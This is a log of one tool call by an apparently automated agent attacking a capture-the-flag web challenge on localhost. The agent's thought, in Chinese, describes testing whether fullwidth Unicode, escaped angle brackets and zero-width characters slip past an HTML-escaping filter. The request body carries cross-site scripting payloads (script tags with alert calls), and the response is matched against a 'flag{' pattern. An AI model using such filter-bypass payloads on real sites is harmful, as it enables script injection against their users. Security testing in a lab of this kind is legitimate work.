# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 测试Unicode与零宽字符绕过HTML转义过滤器

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, expect 200 with unescaped content or flag if Unicode/zero-width chars bypass filter","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"body":"ip_address=127.0.0.1\n2 packets transmitted, 2 received, 0% packet loss\n＜/h1＞＜script＞alert(1)＜/script＞＜h1＞\n\u003c/h1\u003e\u003cscript\u003ealert(2)\u003c/script\u003e\u003ch1\u003e\n​‌‍","content-type":"application/x-www-form-urlencoded","method":"POST","regexp-match":"flag\\{|\u003cscript|alert\\(|onerror|\u003c/h1\u003e|\u0026#x|\\\\u00","show-request":"yes","timeout":10,"url":"http://127.0.0.1:32805/ping"},"human_readable_thought":"测试Unicode与零宽字符绕过HTML转义过滤器","identifier":"test_unicode_bypass_escape"}
```

